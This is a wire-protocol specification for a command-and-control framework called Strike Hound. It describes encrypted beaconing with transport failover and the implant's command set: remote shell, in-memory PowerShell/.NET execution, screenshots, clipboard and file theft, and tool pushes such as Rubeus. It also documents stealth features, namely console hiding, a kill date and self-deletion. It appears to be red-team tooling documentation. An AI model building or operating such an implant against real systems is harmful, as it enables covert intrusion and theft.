# STRIKE HOUND C2 — Wire Protocol v2 (core v0.1)

Status: v0.1 implementation. Payloads are built clean (no tool trailer, no
`tool_dir` in the config) and tools travel to the target on demand as `push`
task chunks.
Scope: agent <-> core communication over TCP, HTTPS and WSS.

## 1. Frame format

All transports carry the same binary frame:

| Offset | Size | Field | Notes |
|---|---|---|---|
| 0 | 4 | magic | ASCII `RCC2` |
| 4 | 1 | type | 1=HELLO, 2=HELLO_ACK, 3=BEACON, 4=TASK |
| 5 | 16 | sid | HELLO: payload tag (8 bytes) + 8 zero bytes. Later: 16-byte session id |
| 21 | 4 | length | uint32 LE, plaintext length (max 8 MiB) |
| 25 | 12 | nonce | random per frame (GCM) |
| 37 | len | ciphertext | AES-256-GCM ciphertext |
| 37+len | 16 | tag | GCM authentication tag |

- Cipher: AES-256-GCM, key = per-payload PSK. Without a build password the PSK is
  32 random bytes (hex in DB). With one, the PSK is
  `PBKDF2-HMAC-SHA256(password, salt, 210000, dkLen=32)` and only the salt,
  iteration count and a one-way verifier are stored server-side.
- AAD: the 25 header bytes before the nonce (`magic..length`).
- Nonce: 12 random bytes from CSPRNG for every frame.
- A frame is rejected on bad magic, bad length, or tag failure.

The server learns the PSK from the HELLO frame: sid in a HELLO carries the
8-byte payload tag; server looks up `payloads.psk` by tag. Every other frame
carries the 16-byte session id; server resolves session -> payload -> PSK.

## 2. Message types

### HELLO (agent -> server), type=1, sid=tag||zeros

Plaintext JSON:

```json
{
  "hostname": "WS01",
  "username": "CORP\\alice",
  "domain": "CORP",
  "os": "Windows 11 (build 22631)",
  "arch": "x64",
  "integrity": "medium",
  "ips": ["10.0.0.15"],
  "pid": 4242,
  "ppid": 1337,
  "uptime_ms": 86400000
}
```

The tag is not in the JSON: the server reads it from the frame header (sid
bytes 0..7). Anything the agent does not know is simply absent; the server
tolerates missing keys.

Without `resume_sid` the server reuses the newest existing session with the same
payload tag and hostname (if any), so running the same payload on the same
machine again after a disconnect brings its record back online under the same
session id.

`resume_sid` (optional, 32 hex) is sent by an agent started with
`--resume <sid>` (the restart behind reconnect on an online session). When the
payload tag matches, the server reuses that session id and upserts the record
with the new `pid` and `last_seen`, which is how a reconnect keeps the same
session.

### HELLO_ACK (server -> agent), type=2, sid=tag||zeros

```json
{ "ok": true, "sid": "<32 hex>", "sleep": 10, "jitter": 20, "server_time": 1760000000000 }
```

The real session id is both in the frame header (subsequent frames) and in
the JSON for convenience. The agent adopts it.

### BEACON (agent -> server), type=3, sid=real

```json
{
  "results": [
    { "id": "<task id>", "ok": true, "output": "desktop\\alice\n", "error": "", "b64": false }
  ],
  "meta": { "sleep": 10, "jitter": 20 }
}
```

`results` may be empty. `b64=true` means `output` is base64 (binary payloads).

### TASK (server -> agent), type=4, sid=real

```json
{
  "tasks": [
    { "id": "<task id>", "type": "shell", "args": { "cmd": "whoami" } }
  ],
  "config": { "sleep": 10, "jitter": 20 }
}
```

`tasks` may be empty. `config` is authoritative; the agent updates its cadence.

## 3. Transport semantics

### 3.1 HTTPS

- Agent: `POST <beacon_path>` with `Content-Type: application/octet-stream` and the frame as body.
- Server: decrypts, processes, waits up to 10 s for a task, responds with one frame.
- HELLO is the first request after start; the agent stores sid in memory.
- Unknown/expired sid or a failed frame => server answers `409` with
  `{"error":"unknown_session"}` and no frame; the agent drops the sid and re-HELLOs
  on the next cycle.
- TLS: certificate validation is disabled by default in the artifact (self-signed C2);
  `tls_verify` config flag exists for lab use with valid certs.

### 3.2 WSS

- Agent: `GET <ws_path>` with WinHTTP WebSocket upgrade.
- Each WebSocket message carries exactly one frame, **base64-encoded as text**.
  RFC 6455 text frames must be valid UTF-8; the ciphertext is not, and both
  cpp-httplib's `send()` and WinHTTP's receive path treat an invalid UTF-8 text
  frame as an error (WinHTTP 12152). Base64 in both directions keeps the
  envelope text without touching the frame layout.
- Server answers each BEACON with a TASK frame after waiting up to 10 s for queued
  work, so interactive tasks ship without waiting a full sleep cycle.
- Server read timeout is 70 s; a timeout is not a disconnect, the handler keeps
  waiting for the next message.
- Max message size 8 MiB (10.7 MiB encoded on the wire).

### 3.3 TCP

- Agent connects to `tcp_port`, sends HELLO frame, reads HELLO_ACK, then loops:
  BEACON frame -> TASK frame, sleeping `sleep +/- jitter` between beacons.
- Server holds the TASK response up to 10 s for interactive latency.
- The frame is length-delimited: 25-byte header, then `12 + len + 16` bytes.
- Connection failures => agent advances its endpoint list (failover) and retries.

## 4. Endpoints list and failover

The artifact embeds an ordered endpoint list:

```json
[
  {"kind":"https","host":"1.2.3.4","port":8443,"path":"/api/v2/beacon","tls":true},
  {"kind":"wss","host":"1.2.3.4","port":8443,"path":"/ws","tls":true},
  {"kind":"tcp","host":"1.2.3.4","port":4445}
]
```

Agent tries the endpoints in order. Any failed connect or exchange advances to the
next endpoint within the same cycle; the last endpoint that answered becomes the
preferred one for the next cycle. If no endpoint answers, the agent backs off
`min(60, max(10, sleep*3))` seconds with 20% jitter and tries again. A rejected
frame or an unknown session on the wire drops the sid, so the next attempt
re-handshakes.

## 5. Config slot (payload embedding)

The template EXE contains a fixed 8204-byte slot:

```
"RCCFG2!" (7 bytes) | version byte (1) | uint32 LE json_len | 8192-byte zero-padded JSON blob
```

The builder copies the template, replaces the slot with the payload config,
and saves the artifact. The agent reads its own file at startup, finds the
marker, validates `json_len <= 8192`, and parses the JSON:

```json
{
  "tag": "0011223344556677",
  "psk": "<64 hex>",
  "endpoints": [ ... ],
  "sleep": 10,
  "jitter": 20,
  "kill_date": 0,
  "tls_verify": false,
  "ver": "0.1.0"
}
```

`psk` is either 32 random bytes or the PBKDF2 output of the build password; the
agent cannot tell the difference and needs no password logic at runtime. The
artifact is the patched template and nothing else — no file is appended after
the PE image and no tool is known to the payload at build time.

### 5.1 Hidden console (PE patch)

When `hidden_console` is set the builder writes `2` (`IMAGE_SUBSYSTEM_WINDOWS_GUI`)
at optional-header offset `+68`, the same offset in PE32 and PE32+. Nothing is
relinked: the entry point stays `mainCRTStartup`, the agent runs windowless, and
stdout/stderr handles point at nothing. Any payload that writes to the console is
unaffected — the handles are simply invalid. The subsystem field is the only byte
pair touched; a `dumpbin /headers` or `pefile` read of the artifact shows
`subsystem: Windows GUI (2)`.

### 5.2 On-demand tool push

The legacy `RCTOOLS1` trailer and `tools` task are not part of this protocol. A
tool from the server catalog reaches a live target as a run of `push` tasks built by the core
(`POST /api/sessions/{sid}/push-tool`):

```json
{
  "path": "C:\\ProgramData\\rc\\tools\\Rubeus.exe",
  "offset": 0,
  "total": 471040,
  "data": "<base64 of up to 512 KB raw>",
  "final": true,
  "sha256": "<64 hex of the whole file>"
}
```

- Chunks are 512 KB raw (`kPushChunk`), base64-encoded (`<= 900 KB` per task,
  well under the 8 MiB frame cap). `offset` is the byte position of the first
  byte in `data`, `total` the full file size (<= 64 MB), `sha256` the digest of
  the full file (sent on every chunk).
- The core enqueues the chunks in one transaction, in order. The database runs
  with 64 KB pages so that commit stays fast even when `./data` is a bind mount
  (4 KB pages turned a 52-chunk 36 MB commit into ~10 s of page-sized host
  writes; 64 KB pages land it around 0.5 s, with an occasional ~1 s WAL
  checkpoint). Server-side the
  base64 chunk is kept in `task_blobs` keyed by task id; the `tasks` row holds
  only the small metadata, and `claim_tasks` splices `data` into the TASK frame
  only for the chunk it is handing to the agent. A beacon claim takes at most
  16 queued tasks and 6 MB of total args bytes (metadata plus out-of-band chunk
  data), FIFO by creation time and rowid (the first task always fits even if
  larger than the budget), so a 26 MB artifact drains across several beacons
  while other queued work still gets through. The blob is deleted when its
  chunk completes or expires. `TASK.config` from a session-level cadence change
  still rides along.
- Agent (`cmd_push`): `offset == 0` creates the file with `CREATE_ALWAYS`; later
  chunks open it for writing and seek to `offset`. Decoded bytes must not
  overrun `total`, base64 must be valid, and when `final` is true the chunk must
  end exactly at `total`; the file is then truncated with `SetEndOfFile`.
- On `final` the agent re-opens the file, reads it whole, hashes it and compares
  with `sha256`. Success answers `verified <sha256> <total> bytes -> <path>`;
  a mismatch answers `sha256 mismatch: ...` and the task is `error`. Every
  non-final chunk answers `chunk <offset>+<len>/<total>`.
- Offsets make a chunk write idempotent: if a beacon is retried the same bytes
  land at the same position. A final chunk arriving after a partial earlier
  write fails the on-disk hash rather than reporting false success.

The task result for `push` is a plain text string in `output`, so it surfaces
identically through the REST task record, the panel and the MCP `wait_task` /
`push_tool` tools.

## 6. Task/result model

Task lifecycle: `queued` -> `sent` -> `done` | `error`.

A result item is `{id, ok, output, error, b64}`. `b64=true` means `output` is
base64 and the server stores it with a `b64:` prefix so the panel can tell binary
from text. Text is capped at 512 KB, binary at 4 MB; the agent caps its own
result backlog at 64 items / 4 MB and drops the oldest under pressure.

Implemented command surface (target: `agent/src/commands.cpp`):

| type | args | behaviour |
|---|---|---|
| `sysinfo` | - | pretty JSON: host, user, domain, os, arch, integrity, ips, pid/ppid, uptime |
| `whoami` | - | user, host, integrity, pid/ppid, enabled privileges |
| `pwd`, `cd` | `path` (cd) | current directory / change it |
| `ls` | `path` optional | `d|f  <mtime>  <size>  <name>` lines, 5000 entry cap |
| `lsjson` | `path` optional | structured JSON: `path`, `parent`, `total`, `truncated`, `entries[{name,dir,size,mtime,hidden}]`; 5000 entry cap after dirs-first sort |
| `cat` | `path`, `max`, `offset` | text, or base64 when the first 4 KB contains NUL |
| `download` | `path`, `offset`, `len` | base64 chunk; refuses offsets past EOF |
| `upload` | `path`, `data`, `offset`, `append` | writes base64 payload, reports bytes |
| `rm`, `mkdir`, `mv`, `cp` | `path` / `from`,`to` | filesystem changes |
| `ps` | - | JSON: `procs[{pid,ppid,user,name,cpu,mem_kb,status}]`, `truncated`, `icons{name→base64 PNG, "@generic"}`; 3000 entry cap; icon sheet dropped when JSON > 500 KB |
| `kill` | `pid` | `OpenProcess(PROCESS_TERMINATE)` + `TerminateProcess` |
| `screenshot` | `monitor` optional | GDI+ capture, JPEG, base64; `monitor` is the 0-based index from `monitors`, absent = full virtual desktop |
| `monitors` | - | JSON array of displays: `index`, `name`, `primary`, `x`, `y`, `width`, `height` (sorted left-to-right, top-to-bottom) |
| `clipboard_get` / `clipboard_set` | `data` | CF_UNICODETEXT |
| `reg` | `op`, `hive`, `key`, `value`, `data`, `kind` | query/enumerate, set string/dword/qword, delete key or value |
| `env`, `drives`, `netstat` | - | environment block; drive types + free space; TCP table with owner pid |
| `exploits` | - | host exploit scan: JSON report (`scanner: strikehound-exploit-scan`, `version: 2`, `data_revision`, `host`, `summary`, `findings[]`, `notes`); each finding is `{id, source (check|cve), name, sev (critical|high|medium|low|info), kind (privesc|lateral|defense), detail, evidence, action, poc}` where `poc` is a verified GitHub exploit/technique URL or `""` when none is public; misconfiguration checks (`CFG-*`) probe the live host, CVE rules compare the build and UBR against the minimum fixed build for the servicing branch and skip branches the vendor does not list; data revision 2026-12-20 (MSRC CVRF + CISA KEV) |
| `shell`, `powershell` | `cmd`, `timeout_ms` | captured stdout+stderr, `[exit=N]` suffix, 512 KB cap |
| `mem_exec` | `mode`, `payload`, `args`, `timeout_ms` | PowerShell script or base64 .NET assembly piped over stdin to a hidden `powershell.exe -EncodedCommand` bootstrap, decoded in memory (`ScriptBlock::Create` / `Assembly.Load`); stdout+stderr with `[exit=N]`, 512 KB cap |
| `exec` | `path`, `args`, `timeout_ms` | `CreateProcess`, returns spawned pid |
| `sleep` | `seconds`, `jitter` | updates the in-memory cadence for the next cycle |
| `killdate` | `ts` | sets the self-termination timestamp (epoch ms, 0 clears) |
| `push` | `path`, `offset`, `total`, `data`, `final`, `sha256` | write one raw file chunk at `offset`; on `final` truncate to `total`, re-read the file and verify the full SHA-256 |
| `exit` | - | finishes the current cycle, sends one final BEACON carrying the result, then terminates the agent |
| `selfdestruct` | - | like `exit`, and spawns `cmd.exe /d /c` with `CREATE_NO_WINDOW` only (one hidden console shared with its `ping` delay, so no window appears on the desktop) that waits ~1 s then runs `del /f /q` on the agent's own executable path (retried once), so the process is gone and its image is removed from disk |
| `disconnect` | - | finishes the cycle, flushes one final BEACON and exits like `exit`; the executable stays on disk (rerunning it re-registers the same session), no process or connection remains on the target, and the session record is left locked |
| `resume` | - | spawns a fresh detached agent (`--resume <sid>`, no console window) whose HELLO carries `resume_sid` so it keeps the same session record, then exits like `exit` |

Screenshot and file chunks arrive as base64 because the transport is JSON; the
panel renders `screenshot` inline and labels other binary results with their size.

`download` stores nothing server-side: the base64 blob sits in the task result and
is re-fetched by offset. `upload` is a single JSON string; for files above ~5 MB
split the call into chunks with `offset` + `append=1`.

Kill date is checked at the top of every cycle: once `now_ms() > kill_date` the
agent exits before any further HELLO or BEACON. It reports nothing, and any task
already handed to it is expired server-side after three beacon intervals.

## 7. Error handling

- Frame too large / bad magic => drop connection.
- GCM failure => drop, log event `proto_reject`.
- Agent errors are reported inside BEACON results (`ok=false`, `error`).
- Server-side unknown sid => `409 {"error":"unknown_session"}`; agent re-handshakes.
- Kill date exceeded => agent exits and reports nothing.

## 8. Compatibility

The frame format is v2. `RCCFG2!` is the config slot magic and the slot version
byte is 1; the config JSON carries no `tool_dir` and sets `"ver":"0.1.0"`.
Payloads and agents must be built from the same source release; an older payload
that expects a tool trailer or `tool_dir` is not supported. Readers of unknown
keys are unaffected in both directions. The database schema is v4 and drops
older tables on first start — export anything you need before upgrading.

The legacy `/api/enroll` and `/api/agent/*` routes are not part of this release.
